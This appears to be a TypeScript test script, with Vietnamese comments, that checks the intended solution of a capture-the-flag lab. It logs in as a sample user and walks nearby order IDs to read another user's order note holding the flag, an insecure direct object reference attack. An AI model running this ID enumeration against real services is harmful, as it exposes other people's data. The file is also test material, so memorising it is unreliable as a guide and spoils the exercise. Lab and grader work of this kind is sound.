import { assert, type Ctx } from '../../cli/harness.ts';

// Chuỗi khai thác dự kiến: đăng nhập alice -> thấy dải id của mình -> duyệt id lân cận -> lấy flag.
export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  const login = await c.post('/api/login', { username: 'alice', password: 'alice123' });
  assert(login.status === 200, 'đăng nhập alice');
  const mine: { id: number }[] = (await c.get('/api/orders')).json();
  assert(mine.length > 0, 'alice có đơn');
  const lo = Math.min(...mine.map((o) => o.id)) - 3,
    hi = Math.max(...mine.map((o) => o.id)) + 3;
  let found: string | undefined;
  for (let id = lo; id <= hi && !found; id++) {
    const r = await c.get(`/api/orders/${id}`);
    if (r.status === 200) {
      const n = r.json().note;
      if (typeof n === 'string' && n.startsWith('FLAG{')) found = n;
    }
  }
  assert(found === ctx.flag('u_student1'), `flag phải đúng của u_student1, nhận ${found}`);
}
